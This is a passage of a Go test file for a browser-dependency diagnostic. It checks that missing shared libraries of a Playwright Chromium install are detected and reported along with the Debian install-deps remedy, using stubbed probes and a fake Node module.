		cacheDirs: func() []string { return []string{cache} },
		needed: func(path string) ([]string, []string, error) {
			return []string{"libok.so.1", "libgone.so.2"}, nil, nil
		},
		libDirs: func() []string { return []string{sysLibDir} },
		runScript: func(ctx context.Context, dir string) ([]byte, error) {
			out, _ := json.Marshal(map[string]any{
				"ok":         false,
				"executable": exePath,
				"error":      "some error",
			})
			return out, nil
		},
		osRelease: func() ([]byte, error) {
			return []byte("ID=ubuntu\nID_LIKE=debian\n"), nil
		},
		goos: "linux",
	}
	proof := proveBrowser(ctx, tmpDir, exec)

	expected := []string{"libgone.so.2"}
	if !reflect.DeepEqual(proof.Missing, expected) {
		t.Errorf("expected Missing=%v, got %v", expected, proof.Missing)
	}
}

func TestDefaultNeeded_ReadsRealELF(t *testing.T) {
	if runtime.GOOS != "linux" {
		t.Skip("test only runs on linux")
	}
	exe, err := os.Executable()
	if err != nil {
		t.Fatal(err)
	}
	needed := defaultProbeExec().needed
	if needed == nil {
		t.Fatal("defaultProbeExec().needed is nil")
	}
	libs, runpath, err := needed(exe)
	if err != nil {
		t.Errorf("default needed() returned error: %v", err)
	}
	// Do not assert specific libraries; just verify it works
	_ = libs
	_ = runpath
}

func TestProveBrowser_NeededErrorLeavesMissingEmpty(t *testing.T) {
	ctx := context.Background()
	tmpDir := t.TempDir()
	cache, exePath := makeCacheFixture(t)

	exec := probeExec{
		trusted:   trustAll,
		cacheDirs: func() []string { return []string{cache} },
		needed: func(path string) ([]string, []string, error) {
			return nil, nil, os.ErrNotExist
		},
		libDirs: func() []string { return []string{t.TempDir()} },
		runScript: func(ctx context.Context, dir string) ([]byte, error) {
			out, _ := json.Marshal(map[string]any{
				"ok":         false,
				"executable": exePath,
				"error":      "some error",
			})
			return out, nil
		},
		osRelease: func() ([]byte, error) {
			return []byte("ID=ubuntu\nID_LIKE=debian\n"), nil
		},
		goos: "linux",
	}
	proof := proveBrowser(ctx, tmpDir, exec)

	if len(proof.Missing) != 0 {
		t.Errorf("expected empty Missing on needed error, got %v", proof.Missing)
	}
	// Falls through to the normal remedy for this OS, as with no missing libraries.
	if !strings.Contains(proof.Remedy, "sudo npx playwright install-deps chromium") {
		t.Errorf("expected the Debian remedy, got %q", proof.Remedy)
	}
}

// The shape a real Ubuntu 24.04 arm64 launch failure produced: the probe
// reports the executable even though the launch never assigned it, so the
// proof can list the libraries and print the install command.
func TestProveBrowser_RealFailureShapeNamesTheLibraries(t *testing.T) {
	ctx := context.Background()
	tmpDir := t.TempDir()
	cache, exePath := makeCacheFixture(t)

	systemLibs := t.TempDir()
	if err := os.WriteFile(filepath.Join(systemLibs, "libc.so.6"), []byte("fake"), 0644); err != nil {
		t.Fatal(err)
	}
	wantMissing := []string{
		"libatk-1.0.so.0",
		"libatspi.so.0",
		"libXcomposite.so.1",
		"libXdamage.so.1",
		"libXfixes.so.3",
		"libXrandr.so.2",
		"libasound.so.2",
		"libgbm.so.1",
	}
	sort.Strings(wantMissing)

	exec := probeExec{
		trusted:   trustAll,
		cacheDirs: func() []string { return []string{cache} },
		needed: func(path string) ([]string, []string, error) {
			libs := append([]string{"libc.so.6"}, wantMissing...)
			return libs, nil, nil
		},
		libDirs: func() []string { return []string{systemLibs} },
		runScript: func(ctx context.Context, dir string) ([]byte, error) {
			out, _ := json.Marshal(map[string]any{
				"ok":         false,
				"executable": exePath,
				"error":      "browserType.launch: Target page, context or browser has been closed",
			})
			return out, nil
		},
		osRelease: func() ([]byte, error) {
			return []byte("ID=ubuntu\nID_LIKE=debian\n"), nil
		},
		goos: "linux",
	}
	proof := proveBrowser(ctx, tmpDir, exec)
	if proof.State != "failed" {
		t.Fatalf("expected state failed, got %q", proof.State)
	}
	if proof.Executable != exePath {
		t.Errorf("executable %q, want %q", proof.Executable, exePath)
	}
	if !reflect.DeepEqual(proof.Missing, wantMissing) {
		t.Errorf("missing %v, want %v", proof.Missing, wantMissing)
	}
	if !strings.Contains(proof.Remedy, "sudo npx playwright install-deps chromium") {
		t.Errorf("remedy %q does not carry the Debian install command", proof.Remedy)
	}
}

// The probe must name the executable when chromium.launch rejects, because
// executablePath() does not launch and is the only way the Go side learns
// which browser to inspect. Runs the real embedded script against a stub.
func TestProbeBrowser_RealScriptReportsExecutableWhenLaunchFails(t *testing.T) {
	if _, err := exec.LookPath("node"); err != nil {
		t.Skip("node not on PATH")
	}

	tmpDir := t.TempDir()
	playwrightDir := filepath.Join(tmpDir, "node_modules", "playwright")
	if err := os.MkdirAll(playwrightDir, 0755); err != nil {
		t.Fatal(err)
	}
	pkg := `{"name":"playwright","type":"module","main":"index.mjs"}`
	if err := os.WriteFile(filepath.Join(playwrightDir, "package.json"), []byte(pkg), 0644); err != nil {
		t.Fatal(err)
	}
	fakeExe := filepath.Join(tmpDir, "chromium-1248", "chrome-linux", "chrome")
	// A JSON string is a valid JavaScript string, so a Windows path with
	// backslashes survives into the stub.
	quotedExe, err := json.Marshal(fakeExe)
	if err != nil {
		t.Fatal(err)
	}
	stubContent := `export const chromium = {
  launch: async () => { throw new Error("browserType.launch: Target page, context or browser has been closed"); },
  executablePath: () => ` + string(quotedExe) + `,
};`
	if err := os.WriteFile(filepath.Join(playwrightDir, "index.mjs"), []byte(stubContent), 0644); err != nil {
		t.Fatal(err)
	}

	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()
	cmd := exec.CommandContext(ctx, "node", "--input-type=module")
	cmd.Dir = tmpDir
	cmd.Stdin = strings.NewReader(probeScript)
	out, err := cmd.CombinedOutput()
	if err != nil {
		t.Fatalf("probe script exited with error: %v\n%s", err, out)
	}

	var result struct {
		OK         bool   `json:"ok"`
		Executable string `json:"executable"`
		Error      string `json:"error"`
	}
	if err := json.Unmarshal([]byte(strings.TrimSpace(string(out))), &result); err != nil {
		t.Fatalf("output is not valid JSON: %s", out)
	}
	if result.OK {
		t.Error("expected ok=false, got true")
	}
	if result.Executable != fakeExe {
		t.Errorf("executable %q, want %q", result.Executable, fakeExe)
	}
	if !strings.Contains(result.Error, "Target page, context or browser has been closed") {
		t.Errorf("error %q does not carry the launch failure", result.Error)
	}
}
